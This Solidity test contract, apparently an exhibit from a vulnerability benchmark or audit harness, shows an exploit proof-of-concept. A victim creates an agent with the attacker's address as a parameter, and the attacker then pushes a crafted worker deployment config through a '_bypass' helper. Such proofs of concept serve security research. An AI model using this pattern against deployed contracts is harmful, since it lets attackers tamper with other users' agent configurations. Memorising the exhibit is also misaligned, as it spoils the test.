// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L11_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    string constant BASE64_PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "https://example.com";
    string constant CRAFTED_CONFIG = "craftedConfig";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        bytes32 requestID = _victimCreatesAgent();

        bytes memory data = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken),
            projectId,
            requestID,
            CRAFTED_CONFIG
        );
        bool ok = _bypass("attackerUpdatesConfig", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function _victimCreatesAgent() private returns (bytes32 requestID) {
        mockToken.mint(VICTIM, 200e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 200e18);
        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(
            projectId,
            BASE64_PROPOSAL,
            ATTACKER,
            SERVER_URL,
            address(mockToken)
        );
    }
}
